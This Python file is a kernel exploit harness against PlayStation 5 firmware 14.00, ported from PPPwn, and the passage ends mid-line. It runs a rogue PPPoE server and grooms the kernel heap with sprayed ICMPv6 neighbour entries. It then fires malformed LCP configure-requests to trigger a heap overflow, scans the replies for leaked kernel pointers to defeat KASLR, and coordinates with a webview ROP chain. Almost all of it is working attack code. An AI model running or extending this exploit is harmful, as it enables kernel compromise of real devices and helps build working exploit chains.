#!/usr/bin/env python3
"""
PS5 14.00 PPPoE groom+leak harness — port of theflow's PPPwn STAGE 0-2 onto our
sppp_lcp_RCR heap overflow (kernel-diff finding N1). Stdlib only; run as root.

Pipeline (see docs/PPPWN_PORT_BRIEF_1400.md):
  1. bring up PPPoE + LCP + IPCP (so the console brings its interface up)
  2. wait for the console's ICMPv6 Router Solicitation -> learn its link-local IPv6
  3. GROOM: spray in6_llentry via unicast ICMPv6 Echo->NS->NA, punching periodic
     HOLES (an un-answered NS leaves no LLE) so our overflow buffer can land in a gap
  4. PIN to CPU0: spam invalid PPPoE session frames (kernel printf -> reschedule ->
     next malloc uses the same per-CPU UMA cache as the sprayed LLEs)
  5. OVERFLOW: fire the LCP configure-request (sppp_lcp_RCR Nak overflow)
  6. SCAN: re-Echo each sprayed neighbour; a console NS (instead of Echo Reply) means
     that LLE was corrupted -> candidate hit. Dump any anomalous ND option (the leak).

The IPv6 ND traffic is RAW ETHERNET (0x86dd) to the console's NIC MAC, NOT inside the
PPP session: the sprayed LLEs live on the physical interface's ND cache but share the
kernel's per-CPU UMA cache with the PPP-path overflow buffer. Only the overflow and the
CPU-pin frames are PPPoE (0x8864).

** DIVERGENCE FROM PPPwn ** our sppp_lcp_RCR overflow writes a mostly-FIXED pattern
(03 04 c0 23 repeating; only type-5 magic options give ~4 attacker bytes), whereas
PPPwn copies option data verbatim and forges a whole fake LLE. So this ports the
groom/scan plumbing faithfully; the *controlled* corruption payload and the exact
leaked-pointer parse offset are gated to P0/P1 of the brief. Until then this proves
groom + land (a reproducible "corrupted LLE detected" signal), which is the scaffold
the controlled leak plugs into.

Usage:
  sudo python3 leak.py --iface eno1 \
       --spray 2048 --hole-start 1024 --hole-space 2 --pin 4000 --corrupt 1 --n 10
  python3 leak.py --selftest        # offline: validate ICMPv6 checksums + framing
"""
import argparse
import os
import socket
import struct
import sys
import time

# ---- link layer / PPPoE ----
ETH_P_ALL = 0x0003
ETHERTYPE_DISC = 0x8863          # PPPoE discovery
ETHERTYPE_SESS = 0x8864          # PPPoE session
ETHERTYPE_IPV6 = 0x86dd          # native IPv6 over Ethernet
BCAST = b"\xff" * 6
PADI, PADO, PADR, PADS, PADT = 0x09, 0x07, 0x19, 0x65, 0xa7
TAG_SVCNAME, TAG_ACNAME, TAG_HOSTUNIQ, TAG_ACCOOKIE = 0x0101, 0x0102, 0x0103, 0x0104
SESSION_ID = 0x0001

# ---- PPP / control protocols ----
PPP_LCP, PPP_IPCP, PPP_IPV6CP = 0xc021, 0x8021, 0x8057
CONF_REQ, CONF_ACK, CONF_NAK, CONF_REJ = 1, 2, 3, 4
TERM_REQ, TERM_ACK, ECHO_REQ, ECHO_REP = 5, 6, 9, 10
CP_PROTOS = (PPP_LCP, PPP_IPCP, PPP_IPV6CP)

# ---- IPv6 / ICMPv6 ----
IPPROTO_ICMPV6 = 58
ICMP6_ECHO_REQ, ICMP6_ECHO_REP = 128, 129
ND_RS, ND_RA, ND_NS, ND_NA, ND_REDIR = 133, 134, 135, 136, 137
NDOPT_SRC_LLADDR, NDOPT_TGT_LLADDR = 1, 2
NA_FLAG_SOLICITED = 0x40000000


# ---------- address / framing helpers ----------
def mac_bytes(s):
    return bytes(int(x, 16) for x in s.split(":"))


def mac_str(b):
    return ":".join("%02x" % x for x in b)


def iface_mac(iface):
    with open("/sys/class/net/%s/address" % iface) as f:
        return mac_bytes(f.read().strip())


def ip6(s):
    return socket.inet_pton(socket.AF_INET6, s)


def ip6_str(b):
    return socket.inet_ntop(socket.AF_INET6, b)


def eth(dst, src, etype, payload):
    return dst + src + struct.pack("!H", etype) + payload


def tlv(t, v=b""):
    return struct.pack("!HH", t, len(v)) + v


def pppoe_disc(code, sid, tags):
    return struct.pack("!BBHH", 0x11, code, sid, len(tags)) + tags


def pppoe_sess(sid, ppp_payload):
    return struct.pack("!BBHH", 0x11, 0x00, sid, len(ppp_payload)) + ppp_payload


def ppp(proto, payload):
    return struct.pack("!H", proto) + payload


def cp(code, ident, data):
    return struct.pack("!BBH", code, ident, 4 + len(data)) + data


# ---------- ICMPv6 ----------
def cksum16(data):
    if len(data) & 1:
        data += b"\x00"
    s = 0
    for i in range(0, len(data), 2):
        s += (data[i] << 8) | data[i + 1]
    s = (s >> 16) + (s & 0xffff)
    s += (s >> 16)
    return (~s) & 0xffff


def icmp6_cksum(src, dst, body):
    ph = src + dst + struct.pack("!I", len(body)) + b"\x00\x00\x00" + bytes([IPPROTO_ICMPV6])
    return cksum16(ph + body)


def icmp6(src, dst, typ, code, rest):
    body = struct.pack("!BBH", typ, code, 0) + rest
    c = icmp6_cksum(src, dst, body)
    return body[:2] + struct.pack("!H", c) + body[4:]


def ipv6(src, dst, payload, nh=IPPROTO_ICMPV6, hlim=255):
    return struct.pack("!IHBB", 0x60000000, len(payload), nh, hlim) + src + dst + payload


def nd_opt(typ, mac):
    return bytes([typ, 1]) + mac                      # len=1 (8-byte unit)


def echo_req(src, dst, ident=0x4141, seq=1, data=b"ECHOMARK"):
    return icmp6(src, dst, ICMP6_ECHO_REQ, 0, struct.pack("!HH", ident, seq) + data)


def neigh_adv(src, dst, target, mac):
    rest = struct.pack("!I", NA_FLAG_SOLICITED) + target + nd_opt(NDOPT_TGT_LLADDR, mac)
    return icmp6(src, dst, ND_NA, 0, rest)


def neigh_sol(src, dst, target, mac):
    rest = b"\x00\x00\x00\x00" + target + nd_opt(NDOPT_SRC_LLADDR, mac)
    return icmp6(src, dst, ND_NS, 0, rest)


# ---------- incoming parse ----------
def parse_session(payload):
    """PPPoE session body -> (ppp_proto, cp_body). Handles 1-byte PFC proto."""
    if len(payload) < 8:
        return None
    body = payload[6:6 + (struct.unpack("!H", payload[4:6])[0])]
    if not body:
        return None
    if body[0] & 0x01:                                 # protocol-field-compressed
        return body[0], body[1:]
    if len(body) < 2:
        return None
    return struct.unpack("!H", body[0:2])[0], body[2:]


def parse_icmp6(ipkt):
    """Raw IPv6 packet bytes -> dict or None."""
    if len(ipkt) < 40 or (ipkt[0] >> 4) != 6:
        return None
    nh = ipkt[6]
    src, dst = ipkt[8:24], ipkt[24:40]
    off = 40
    if nh != IPPROTO_ICMPV6 or len(ipkt) < off + 4:
        return None
    typ, code = ipkt[off], ipkt[off + 1]
    return {"type": typ, "code": code, "src": src, "dst": dst,
            "body": ipkt[off + 4:], "raw": ipkt}


def icmp6_options(body, start):
    """Walk ND options from `body[start:]`; yield (type, raw_option_bytes)."""
    off = start
    out = []
    while off + 2 <= len(body):
        otype, olen = body[off], body[off + 1]
        if olen == 0:
            break
        seg = body[off:off + olen * 8]
        out.append((otype, seg))
        off += olen * 8
    return out


# ---------- overflow payload (our sppp_lcp_RCR primitive) ----------
def build_overflow_options(n, optlen=2):
    """n short auth-protocol (type 3) options + a valid MRU terminator.
    Each type-3/len-2 option makes the Nak writer emit a fixed 4 bytes while input
    advanced 2 -> ~2N controlled-size overflow, content 03 04 c0 23 repeating."""
    return bytes([3, optlen]) * n + bytes([1, 4, 0x05, 0xdc])


# ---------- P0 controlled overflow (magic-number option -> ~M at victim[0..3]) ----------
# Nak output per input option (findings P0): PAP short `03 02` -> 4B `03 04 c0 23`
# (input 2, out 4 => +2 overflow each); magic short `05 02`+M4 -> 6B `05 06 ~M`
# (input 6, out 6 => neutral, but injects 4 controlled bytes `~M`). Placing k=m_tail+2
# PAP shorts before the magic short aligns `~M` to the malloc(len) boundary so it lands
# at victim[0..3]; the m_tail trailing PAP naks fill victim[4..].
def magic4_for_buf1(buf1):
    """Return (M, victim0_3): the 4-byte console magic M to set so the magic nak's
    big-endian ~M puts `buf1` at victim[1] (the ip6opt hdrlen -> OOB read length)."""
    victim = bytes([0xff, buf1 & 0xff, 0xff, 0xff])   # desired ~M (big-endian)
    M = bytes(b ^ 0xff for b in victim)               # M = ~victim
    return M, victim


def build_confnak_magic(M):
    """LCP Conf-Nak option that sets the console's magic to M (handler 806b2b60,
    gated opts&0x20 + len==6). M must differ from ~old_magic (else random regen)."""
    return bytes([5, 6]) + M


def build_controlled_options(buf1, m_tail=4):
    """P0 overflow Conf-Req options: k PAP + 1 magic-short(M) + m_tail PAP, with
    k=m_tail+2. Returns (options, predicted_victim, M). predicted_victim is the byte
    image written past the malloc(len) boundary into the adjacent 30-zone item."""
    M, v03 = magic4_for_buf1(buf1)
    k = m_tail + 2
    opts = bytes([3, 2]) * k + bytes([5, 2]) + M + bytes([3, 2]) * m_tail
    victim = v03 + bytes([3, 4, 0xc0, 0x23]) * m_tail
    return opts, victim, M


# ---------- r_hdrlen leak (network-side readback via ether_output fast path) ----------
# Decomp-verified (14.22 ether_output 0x806f8490 / 13.60 0x806ff460, see
# 14.22/finding-n1-lle-leak-RE.md): the ro_lle fast path does
#   memcpy(m->m_data, in6_llentry+0x20, in6_llentry[0x38])   -- UNCAPPED, no canary/CFI
# gated ONLY by (lle+0x70 & 8). The +0x3c/+0x3e test merely guards a callback we WANT
# skipped. Enlarging r_hdrlen (lle+0x38, normally 0x0e) past 0x0e prepends that many
# bytes of lle+0x20 onto the next frame the console sends that neighbour, leaking the
# adjacent 512-zone heap onto the wire. The Echo Reply is pushed back by (r_hdrlen-14)
# leaked bytes, so the marker's offset in the reply reveals r_hdrlen. The fixed overflow
# pattern already carries a qualifying length byte (0xc0); no controlled byte is needed.
LEAK_MARKER = b"ECHOMARK"     # echo_req payload; its offset in the reply reveals r_hdrlen
_REPLY_HDR = 48              # IPv6(40) + ICMPv6 echo header(8) ahead of the echo data

# (in6_llentry offset, label) for 8-byte LE words worth surfacing; leaked[j]=lle[0x2e+j]
LLE_LEAK_FIELDS = ((0x40, "lle_tbl heap ptr"), (0x50, ".text callback (KASLR)"),
                   (0x58, "la_hold"), (0xb8, "callout fn (.text)"))


def find_leak(payload, marker=LEAK_MARKER):
    """payload = a console Echo Reply minus its 14-byte Ethernet header. If r_hdrlen was
    enlarged the marker sits (r_hdrlen-14) bytes later than a normal reply. Returns
    (r_hdrlen, leaked_bytes) with leaked[j] = in6_llentry[0x2e+j], else None."""
    idx = payload.find(marker)
    if idx <= _REPLY_HDR:            # normal reply: marker at +48, nothing leaked
        return None
    leaked_len = idx - _REPLY_HDR
    return 14 + leaked_len, payload[:leaked_len]


def kptr_tag(w):
    hi = w >> 32
    if hi == 0xffffffff:
        return "  <- KERNEL .text/data ptr"
    if (w >> 48) in (0xffff, 0xfffe) and hi:
        return "  <- heap/DMAP ptr?"
    return ""


def leak_fields(leaked):
    """Yield (lle_off, label, qword, tag) for each LLE_LEAK_FIELDS word present in leaked."""
    for off, label in LLE_LEAK_FIELDS:
        j = off - 0x2e
        if 0 <= j and j + 8 <= len(leaked):
            w = struct.unpack("<Q", leaked[j:j + 8])[0]
            yield off, label, w, kptr_tag(w)


def lcp_magic(opts):
    """Extract the Magic-Number (type 5, len 6) from LCP Conf-Req options, else None."""
    off = 0
    while off + 2 <= len(opts):
        t, ol = opts[off], opts[off + 1]
        if ol < 2:
            break
        if t == 5 and ol == 6 and off + 6 <= len(opts):
            return opts[off + 2:off + 6]
        off += ol
    return None


def build_leak_overflow(n, magic=b"\x00\x00\x00\x00", optlen=2):
    """Overflow Conf-Req for the r_hdrlen leak. A Magic-Number option FIRST forces a
    6-byte nak (05 06 ~M) at the output front, phase-shifting the trailing PAP pattern
    by 2 so a landed in6_llentry's +0x38 (always 4-aligned) receives 0xc0 (r_hdrlen=192)
    instead of the phase-0 0x03 the plain pattern is locked to. Use an EVEN n so +0x38
    lands on the 0xc0 lane. `magic` should equal the console's own magic (loopback ->
    guaranteed nak); 0 is the RFC fallback. See 14.22/finding-n1-lle-leak-RE.md."""
    return bytes([5, 6]) + magic + bytes([3, optlen]) * n + bytes([1, 4, 0x05, 0xdc])


class Harness:
    def __init__(self, a):
        self.a = a
        self.iface = a.iface
        self.src = iface_mac(a.iface)
        self.dst = mac_bytes(a.target) if a.target else None
        self.sid = SESSION_ID
        self.hostuniq = b""
        self.svcname = b""
        self.cons_magic = None       # console's LCP magic (for the leak overflow's phase-shift nak)
        self.target_ip6 = None
        self.our_ip6 = ip6("fe80::1")
        self.s = socket.socket(socket.AF_PACKET, socket.SOCK_RAW, socket.htons(ETH_P_ALL))
        self.s.bind((a.iface, 0))
        self._promisc(a.iface)   # catch the console's per-address solicited-node NS

    def _promisc(self, iface):
        # Without this the NIC filters the solicited-node multicast groups the console
        # uses to resolve each sprayed address, so no NS ever arrives. Reverts on close.
        SOL_PACKET, PACKET_ADD_MEMBERSHIP, PACKET_MR_PROMISC = 263, 1, 1
        mreq = struct.pack("IHH8s", socket.if_nametoindex(iface), PACKET_MR_PROMISC, 0, b"")
        self.s.setsockopt(SOL_PACKET, PACKET_ADD_MEMBERSHIP, mreq)

    # -- raw send --
    def tx(self, frame, what=None):
        self.s.send(frame)
        if what and self.a.verbose:
            print("[>] %-12s %d bytes" % (what, len(frame)))

    def tx_sess(self, ppp_payload, what=None):
        self.tx(eth(self.dst, self.src, ETHERTYPE_SESS, pppoe_sess(SESSION_ID, ppp_payload)), what)

    def tx_ip6(self, src6, payload, what=None):
        self.tx(eth(self.dst, self.src, ETHERTYPE_IPV6, ipv6(src6, self.target_ip6, payload)), what)

    # -- housekeeping so the link stays up while we wait --
    def housekeep(self, etype, src, payload):
        if etype == ETHERTYPE_DISC:
            code = payload[1]
            tags = {}
            off = 6
            while off + 4 <= len(payload):
                t, tlen = struct.unpack("!HH", payload[off:off + 4])
                tags[t] = payload[off + 4:off + 4 + tlen]
                off += 4 + tlen
            self.hostuniq = tags.get(TAG_HOSTUNIQ, self.hostuniq)
            self.svcname = tags.get(TAG_SVCNAME, self.svcname)
            if code == PADI:
                self.dst = src
                self.tx(eth(self.dst, self.src, ETHERTYPE_DISC, pppoe_disc(PADO, 0,
                        tlv(TAG_SVCNAME, self.svcname) + tlv(TAG_ACNAME, b"isp") +
                        tlv(TAG_ACCOOKIE, b"\x00" * 16) + tlv(TAG_HOSTUNIQ, self.hostuniq))), "PADO")
            elif code == PADR:
                self.dst = src
                self.tx(eth(self.dst, self.src, ETHERTYPE_DISC, pppoe_disc(PADS, SESSION_ID,
                        tlv(TAG_SVCNAME) + tlv(TAG_HOSTUNIQ, self.hostuniq))), "PADS")
        elif etype == ETHERTYPE_SESS:
            pr = parse_session(payload)
            if not pr:
                return
            proto, cbody = pr
            if proto not in CP_PROTOS or len(cbody) < 4:
                return
            code, ident, ln = cbody[0], cbody[1], struct.unpack("!H", cbody[2:4])[0]
            opts = cbody[4:ln]
            if code == CONF_REQ:
                if proto == PPP_LCP:
                    mg = lcp_magic(opts)
                    if mg:
                        self.cons_magic = mg   # learn it so the leak overflow can force a loopback nak
                # ACK the console's options verbatim, then request our own (empty = accept)
                self.tx_sess(ppp(proto, cp(CONF_ACK, ident, opts)))
                self.tx_sess(ppp(proto, cp(CONF_REQ, ident, b"")))
            elif code == ECHO_REQ and proto == PPP_LCP:
                self.tx_sess(ppp(PPP_LCP, cp(ECHO_REP, ident, cbody[4:])))

    def frames(self):
        while True:
            data = self.s.recv(65535)
            if len(data) < 14:
                continue
            etype = struct.unpack("!H", data[12:14])[0]
            yield etype, data[6:12], data[14:]

    def pump(self, match, timeout):
        """Process frames (auto-housekeeping) until `match(...)` returns non-None or timeout."""
        deadline = time.time() + timeout
        while time.time() < deadline:
            self.s.settimeout(max(0.01, deadline - time.time()))
            try:
                etype, src, payload = next(self.frames())
            except socket.timeout:
                return None
            self.housekeep(etype, src, payload)
            if etype == ETHERTYPE_IPV6:
                m = match(parse_icmp6(payload))
                if m is not None:
                    return m
        return None

    # -- phase 1: bring the link up and learn the console's link-local --
    def bring_up(self):
        print("[*] waiting for the console (set its network to PPPoE now)...")
        self.s.settimeout(None)
        for etype, src, payload in self.frames():
            self.housekeep(etype, src, payload)
            if self.dst and etype == ETHERTYPE_IPV6:
                m = parse_icmp6(payload)
                if m and m["type"] == ND_RS:
                    self.target_ip6 = m["src"]
                    print("[+] console link-local = %s (iface up)" % ip6_str(self.target_ip6))
                    return True
            # also accept an unsolicited NS from the console as "interface up"
            if self.dst and etype == ETHERTYPE_IPV6:
                m = parse_icmp6(payload)
                if m and m["type"] == ND_NS and self.target_ip6 is None:
                    self.target_ip6 = m["src"]
                    if self.target_ip6 == b"\x00" * 16:
                        self.target_ip6 = None
                        continue
                    print("[+] console link-local = %s (via NS)" % ip6_str(self.target_ip6))
                    return True

    def src6_for(self, i):
        return ip6("fe80::%04x:41ff:9f9f:41ff" % (i & 0xffff))

    def is_hole(self, i):
        return i >= self.a.hole_start and (i % self.a.hole_space == 0)

    # -- phase 2: spray in6_llentry (+ holes) --
    def groom(self):
        print("[*] grooming: spraying %d in6_llentry (holes from %d every %d)..."
              % (self.a.spray, self.a.hole_start, self.a.hole_space))
        sprayed = missed = 0
        for i in range(self.a.spray):
            s6 = self.src6_for(i)
            self.tx_ip6(s6, echo_req(s6, self.target_ip6))
            # wait for the console's NS asking who-has s6
            got = self.pump(lambda m: m if (m and m["type"] == ND_NS) else None, 0.2)
            if got is None:
                missed += 1
            if self.is_hole(i):
                continue                                   # leave a hole: no LLE created
            if got is not None:
                self.tx_ip6(s6, neigh_adv(s6, self.target_ip6, s6, self.src))
                sprayed += 1
            if i % 32 == 0:
                print("    spray %d/%d  LLE=%d miss=%d     \r"
                      % (i, self.a.spray, sprayed, missed), end="", flush=True)
        print("\n[+] groom done: %d LLE sprayed, %d NS misses" % (sprayed, missed))
        if sprayed == 0:
            print("[-] 0 LLEs: console never NS'd our Echoes. Check promisc/cable; "
                  "the console may still be mid-PPPoE-connect (let it finish, then rerun).")

    # -- phase 3: pin to CPU0 --
    def pin(self):
        # Session-VALID frames with an unknown PPP protocol: the console's sppp input
        # runs in netisr on the RX CPU (the pin effect) and replies Protocol-Reject,
        # but the PPPoE session stays up -> the link survives, so the webview's beacons
        # still reach the host. (The old empty-payload SESS frame had no PPPoE header,
        # so the console treated it as invalid and tore the link down -> lost beacons.)
        print("[*] pinning to CPU0: %d PPPoE frames (unknown-proto, session-safe)..." % self.a.pin)
        frame = eth(self.dst, self.src, ETHERTYPE_SESS,
                    pppoe_sess(self.sid, ppp(0x4021, b"\x00\x00\x00\x00")))
        for _ in range(self.a.pin):
            self.tx(frame)
            time.sleep(0.0005)
        print("[+] pin done")

    # -- phase 4: fire the overflow --
    def overflow(self):
        if self.a.no_shift:
            opts = build_overflow_options(self.a.n, self.a.optlen)       # plain pattern (panic/sweep)
            print("[*] overflow(plain): %d conf-reqs, n=%d buf=malloc(%d) out~=%d overflow~=%d"
                  % (self.a.corrupt, self.a.n, len(opts), 4 * self.a.n + 4,
                     4 * self.a.n + 4 - len(opts)))
        else:
            magic = self.cons_magic or b"\x00\x00\x00\x00"
            opts = build_leak_overflow(self.a.n, magic, self.a.optlen)
            malloc = len(opts) - 4
            out = 6 + 4 * self.a.n + 4            # magic nak(6) + PAP naks(4n) + MRU nak(4)
            print("[*] overflow(leak): %d conf-reqs, n=%d(%s) magic=%s malloc=%d out~=%d spill~=%d"
                  % (self.a.corrupt, self.a.n, "even" if self.a.n % 2 == 0 else "ODD!",
                     magic.hex() + ("" if self.cons_magic else " (fallback 0)"),
                     malloc, out, out - malloc))
            if self.a.n % 2:
                print("    [!] n is ODD -> +0x38 lands on the 0x03 lane (no leak); use an even n")
        for _ in range(self.a.corrupt):
            self.tx_sess(ppp(PPP_LCP, cp(CONF_REQ, self.a.ident, opts)))
            time.sleep(0.01)

    # -- phase 5: scan sprayed LLEs for an r_hdrlen leak (ether_output fast path) --
    def _sniff_reply(self, s6, timeout):
        """Watch frames for the console's reply to our Echo to s6. Returns
        ("reply", payload) for an Echo Reply (marker present), ("resolicit", None) if
        the console re-solicits s6 (entry evicted/unusable), else None. payload is
        frame[14:] (Ethernet header already stripped by frames())."""
        deadline = time.time() + timeout
        while time.time() < deadline:
            self.s.settimeout(max(0.01, deadline - time.time()))
            try:
                etype, src, payload = next(self.frames())
            except socket.timeout:
                return None
            if etype != ETHERTYPE_IPV6:
                self.housekeep(etype, src, payload)
                continue
            if src == self.dst and LEAK_MARKER in payload:
                return ("reply", payload)
            m = parse_icmp6(payload)
            if m and m["type"] == ND_NS and m["body"][4:20] == s6:
                return ("resolicit", None)
        return None

    def _report_leak(self, i, s6, r_hdrlen, leaked):
        print("\n[!] LEAK at i=%d (%s): r_hdrlen=0x%02x -> %d bytes leaked from in6_llentry"
              % (i, ip6_str(s6), r_hdrlen, len(leaked)))
        print("    raw (lle+0x2e..): %s" % leaked.hex())
        for off, label, w, tag in leak_fields(leaked):
            print("    lle+0x%02x  %-24s = 0x%016x%s" % (off, label, w, tag))
        os.makedirs("logs", exist_ok=True)
        with open(os.path.join("logs", "llleak.bin"), "ab") as f:
            f.write(struct.pack("!HB", i & 0xffff, len(leaked) & 0xff) + leaked)

    def scan(self):
        if self.a.no_groom:
            print("[*] --no-groom: scan skipped (no LLEs sprayed)")
            return None
        print("[*] scanning %d neighbours for an r_hdrlen leak (ether_output fast path)..."
              % self.a.spray)
        replies = leaks = resolicited = 0
        first_hit = None
        for i in reversed(range(self.a.spray)):
            if self.is_hole(i):
                continue
            s6 = self.src6_for(i)
            self.tx_ip6(s6, echo_req(s6, self.target_ip6, data=LEAK_MARKER))
            hit = self._sniff_reply(s6, 0.3)
            if hit is None:
                continue
            kind, payload = hit
            if kind == "resolicit":
                resolicited += 1                 # LLE evicted/+0x70 smashed -> re-resolve, no leak
                continue
            replies += 1
            lk = find_leak(payload)
            if lk:
                leaks += 1
                if first_hit is None:
                    first_hit = i
                self._report_leak(i, s6, *lk)
                if not self.a.leak_all:
                    print("[+] first leak captured (pass --leak-all to sweep every neighbour)")
                    return i
            else:
                # healthy, normal-length reply: refresh so the entry survives a later pass
                self.tx_ip6(s6, neigh_adv(s6, self.target_ip6, s6, self.src))
            if i % 64 == 0:
                print("    scan %d  replies=%d leaks=%d resolicit=%d\r"
                      % (i, replies, leaks, resolicited), end="", flush=True)
        print("\n[%s] scan done: %d replies, %d LEAK(s), %d re-solicited"
              % ("+" if leaks else "-", replies, leaks, resolicited))
        if not leaks and replies:
            print("    replies came back normal-length -> the overflow missed every LLE's +0x38,"
                  " or smashed +0x70 (clears the fast-path valid bit). Tune --n / groom density;"
                  " see 14.22/finding-n1-lle-leak-RE.md.")
        return first_hit

    def alive(self, timeout=3.0):
        """ND-based liveness: solicit the console's OWN link-local; it NA's back if alive.
        (LCP echo is unreliable here: our bad overflow conf-req knocks LCP out of Opened,
        so a live console stops answering LCP echoes -> false 'panicked'.)"""
        deadline = time.time() + timeout
        nxt = 0.0
        while time.time() < deadline:
            now = time.time()
            if now >= nxt:
                ns = neigh_sol(self.our_ip6, self.target_ip6, self.target_ip6, self.src)
                self.tx(eth(self.dst, self.src, ETHERTYPE_IPV6,
                            ipv6(self.our_ip6, self.target_ip6, ns)))
                nxt = now + 0.5
            self.s.settimeout(max(0.01, min(nxt, deadline) - now))
            try:
                etype, src, payload = next(self.frames())
            except socket.timeout:
                continue
            if etype == ETHERTYPE_IPV6:
                m = parse_icmp6(payload)
                if m and m["type"] == ND_NA:
                    return True
            self.housekeep(etype, src, payload)
        return False

    def _fire_and_check(self, n):
        self.a.n = n
        self.overflow()
        time.sleep(0.4)
        return self.alive()

    def run(self):
        print("[*] iface=%s host_mac=%s" % (self.iface, mac_str(self.src)))
        if not self.bring_up():
            print("[-] link never came up")
            return
        if self.a.no_groom:
            print("[*] --no-groom: skipping spray/pin (A/B adjacency baseline)")
        else:
            self.groom()
            self.pin()
        if self.a.sweep:
            lo, hi = self.a.sweep
            print("[*] sweep n=%d..%d (one session, liveness after each fire)" % (lo, hi))
            for n in range(lo, hi + 1):
                ok = self._fire_and_check(n)
                print("[=] n=%2d -> %s" % (n, "SURVIVED" if ok else "PANICKED"))
                if not ok:
                    print("[=] survivable window = n in [%d..%d]; panic starts at n=%d"
                          % (lo, n - 1, n))
                    return
            print("[=] sweep done: all of n=%d..%d survived (panic threshold is >%d)"
                  % (lo, hi, hi))
            return
        if self._fire_and_check(self.a.n):
            print("[+] console SURVIVED the overflow -> scanning for a leakable corruption")
            self.scan()
        else:
            print("[-] console PANICKED (no ND reply). n=%d is above the survivable threshold:\n"
                  "    the overflow hit critical/unmapped memory. Lower --n, or (Path B) groom a\n"
                  "    small-zone victim with a length field; (Path A) needs P0 controlled bytes." % self.a.n)


    # ---------- inject mode: trip sppp_lcp_RCR into a live pppoe-server session ----------
    def learn_session(self, timeout=120):
        """Sniff eno1 for a PPPoE session frame FROM the console (src != our MAC) to
        learn the session id + console MAC that pppoe-server established."""
        self.s.settimeout(timeout)
        deadline = time.time() + timeout
        while time.time() < deadline:
            self.s.settimeout(max(0.01, deadline - time.time()))
            try:
                etype, src, payload = next(self.frames())
            except socket.timeout:
                return None
            if etype == ETHERTYPE_SESS and src != self.src and len(payload) >= 6:
                sid = struct.unpack("!H", payload[2:4])[0]
                return sid, src
        return None

    def tx_sess_to(self, dst, sid, ppp_payload, what=None):
        self.tx(eth(dst, self.src, ETHERTYPE_SESS, pppoe_sess(sid, ppp_payload)), what)

    def session_alive(self, cons_mac, timeout=6.0):
        """After injection: True if the console is still exchanging PPPoE frames
        (link survived); False if it went silent (likely panic/reboot)."""
        deadline = time.time() + timeout
        while time.time() < deadline:
            self.s.settimeout(max(0.01, deadline - time.time()))
            try:
                etype, src, payload = next(self.frames())
            except socket.timeout:
                continue
            if etype in (ETHERTYPE_SESS, ETHERTYPE_DISC) and src == cons_mac:
                return True
        return False

    def _open_udp(self, port):
        us = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        us.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        us.bind(("0.0.0.0", port))
        return us

    def _wait_udp_signal(self, us, port, timeout=180.0):
        """Block until the webview's in-ROP UDP signal arrives, so the overflow
        fires inside the payload's nanosleep window (phase-2 read-back)."""
        us.settimeout(timeout)
        print("[*] waiting for webview UDP signal on :%d ..." % port)
        try:
            _, addr = us.recvfrom(64)
            print("[+] signal from %s -> firing overflow now" % (addr,))
        except socket.timeout:
            print("[-] no UDP signal in %ds -> firing anyway" % int(timeout))

    def _collect_udp_results(self, us, port, timeout=8.0):
        """Collect the webview's read-back region shipped over UDP after the overflow.
        This is the reliable result channel: the HTTP beacons travel over the PPPoE
        link, which the overflow often drops before poc_main can POST them."""
        SLOT, HEADER = 96, b"\x00\x12\x00\x09"  # must match n1_readback.js OUTCAP + rthdr header
        print("[*] collecting UDP read-back on :%d (up to %.0fs)..." % (port, timeout))
        data = b""
        deadline = time.time() + timeout
        while time.time() < deadline:
            try:
                us.settimeout(max(0.1, deadline - time.time()))
                pkt, _ = us.recvfrom(4096)
            except socket.timeout:
                break
            if len(pkt) == 1:  # 1-byte marker ('R' = read-back phase reached), not data
                print("    [marker] read-back phase reached (chain alive past the overflow)")
                continue
            data += pkt
        if not data:
            print("[-] no UDP read-back (link died before send, or overflow missed our victims)")
            return
        path = os.path.join("logs", "readback.bin")
        with open(path, "wb") as f:
            f.write(data)
        nslots = len(data) // SLOT
        hits = [(m, data[m * SLOT:(m + 1) * SLOT]) for m in range(nslots)
                if data[m * SLOT:m * SLOT + 4] != HEADER or any(b != 0xa1 for b in data[m * SLOT + 4:(m + 1) * SLOT])]
        print("[+] UDP read-back: %d bytes, %d slots, %d changed -> %s" % (len(data), nslots, len(hits), path))
        for m, s in hits[:6]:
            print("    HIT slot[%d] smear-sig=%d bytes=%s" % (m, int(b"\x03\x04\xc0\x23" in s), s[:48].hex()))

    def run_inject(self):
        """Host half of the leak: pppoe-server owns the link (serving the webview);
        we sniff that session and inject the magic-set Conf-Nak + controlled overflow
        Conf-Req so sppp_lcp_RCR corrupts an adjacent ip6opt buffer's hdrlen."""
        print("[*] inject mode: iface=%s host_mac=%s" % (self.iface, mac_str(self.src)))
        print("[*] learning the live pppoe-server session (console must be connected)...")
        got = self.learn_session()
        if not got:
            print("[-] no console PPPoE session seen. Is serve_ppp.sh up + console linked?")
            return
        sid, cons_mac = got
        self.dst = cons_mac  # pin()/overflow frames target the console
        self.sid = sid       # use the live session id so pin frames stay session-valid
        print("[+] session id=0x%04x console=%s" % (sid, mac_str(cons_mac)))
        buf1 = self.a.leak_buf1
        opts, victim, M = build_controlled_options(buf1, self.a.m_tail)
        print("[*] controlled overflow: set magic M=%s -> victim[0..3]=%s (buf[1]=0x%02x),"
              " then victim[4..]=03 04 c0 23*%d  (malloc %d, overflow ~%d)"
              % (M.hex(), victim[:4].hex(), victim[1], self.a.m_tail, len(opts),
                 4 * (self.a.m_tail + 2) + 6 - len(opts)))
        us = None
        if self.a.wait_udp:
            us = self._open_udp(self.a.wait_udp)
            self._wait_udp_signal(us, self.a.wait_udp)
        if self.a.pin:
            self.pin()  # lock netisr's per-CPU UMA cache to CPU0 (match the webview's cpuset pin)
        for r in range(self.a.corrupt):
            # 1) set the console's magic so the magic-nak emits the ~M we want
            self.tx_sess_to(cons_mac, sid,
                            ppp(PPP_LCP, cp(CONF_NAK, self.a.ident, build_confnak_magic(M))),
                            "set-magic")
            time.sleep(0.02)
            # 2) fire the overflow Conf-Req
            self.tx_sess_to(cons_mac, sid,
                            ppp(PPP_LCP, cp(CONF_REQ, self.a.ident, opts)), "overflow")
            time.sleep(0.05)
        print("[+] injected %d overflow(s). Checking the link survived..." % self.a.corrupt)
        if us is not None:
            self._collect_udp_results(us, self.a.wait_udp)
            us.close()
        if self.session_alive(cons_mac):
            print("[+] link ALIVE -> webview can now getsockopt() each sprayed socket;\n"
                  "    the one returning ~1KB (signature 05 06 %s 03 04 c0 23) is the OOB read."
                  % bytes(b ^ 0xff for b in M).hex())
        else:
            print("[-] console went SILENT (likely panic). Overflow hit a list-linked\n"
